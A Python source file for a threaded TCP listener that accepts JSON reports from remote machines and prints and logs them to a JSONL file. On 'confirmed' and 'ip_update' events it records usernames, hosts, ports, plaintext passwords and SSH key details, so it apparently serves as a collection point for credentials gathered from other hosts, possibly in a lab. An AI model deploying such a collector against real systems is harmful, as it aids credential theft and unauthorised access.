import json
import os
import socket
import threading
from datetime import datetime, timezone

HOST = "0.0.0.0"
PORT = int(os.environ.get("PORT", "9090"))
MAX_CONCURRENT_CLIENTS = int(os.environ.get("MAX_CONCURRENT_CLIENTS", "64"))
CLIENT_TIMEOUT_SEC = float(os.environ.get("CLIENT_TIMEOUT_SEC", "15"))

LOG_DIR = os.environ.get("LOG_DIR", "/var/log/lab_socket")
LOG_FILE = os.path.join(LOG_DIR, "events.jsonl")

_log_lock = threading.Lock()
_conn_semaphore = threading.Semaphore(MAX_CONCURRENT_CLIENTS)


def write_log(record: dict) -> None:
    line = json.dumps(record) + "\n"
    with _log_lock:
        os.makedirs(LOG_DIR, exist_ok=True)
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(line)


def format_event_line(ts: str, peer_ip: str, parsed: dict) -> str:
    machine = parsed.get("machine", "unknown")
    ip = parsed.get("host_ip", peer_ip)
    ev = parsed.get("event", "msg")
    msg = parsed.get("message", "")

    if ev in ("confirmed", "ip_update"):
        user = parsed.get("username", "")
        host = parsed.get("host_ip", ip)
        port = parsed.get("port", "")
        password = parsed.get("password", "")
        priv_key = parsed.get("private_key_path", "")
        pub_key = parsed.get("public_key", "")
        return (
            f"[{ts}] [{machine} @ {ip}] END | user={user} | host={host} | "
            f"port={port} | pass={password} | priv_key={priv_key} | pub_key={pub_key}"
        )

    return f"[{ts}] [{machine} @ {ip}] [{str(ev).upper()}] {msg}"


def handle_client(conn: socket.socket, addr: tuple[str, int]) -> None:
    try:
        conn.settimeout(CLIENT_TIMEOUT_SEC)
        chunks: list[bytes] = []
        while True:
            try:
                data = conn.recv(4096)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)

        raw = b"".join(chunks).decode("utf-8", errors="replace").strip()
        if raw:
            ts = datetime.now(timezone.utc).isoformat()
            entry = {"timestamp": ts, "peer_ip": addr[0], "raw": raw}
            try:
                parsed = json.loads(raw)
                entry["data"] = parsed
                print(format_event_line(ts, addr[0], parsed), flush=True)
            except json.JSONDecodeError:
                print(f"[{ts}] [{addr[0]}] {raw}", flush=True)

            write_log(entry)
            try:
                conn.sendall(b'{"status":"ok"}\n')
            except OSError:
                pass
    except OSError as exc:
        print(f"[!] Client {addr[0]}:{addr[1]} socket error: {exc}", flush=True)
    finally:
        try:
            conn.close()
        finally:
            _conn_semaphore.release()


def main() -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, PORT))
        srv.listen(128)
        print(
            f"Listening on {HOST}:{PORT} (max_clients={MAX_CONCURRENT_CLIENTS}, timeout={CLIENT_TIMEOUT_SEC}s)...",
            flush=True,
        )

        while True:
            conn, addr = srv.accept()
            if not _conn_semaphore.acquire(blocking=False):
                print(f"[!] Max concurrent clients ({MAX_CONCURRENT_CLIENTS}) reached; rejecting {addr[0]}", flush=True)
                conn.close()
                continue

            threading.Thread(
                target=handle_client,
                args=(conn, addr),
                daemon=True,
            ).start()


if __name__ == "__main__":
    main()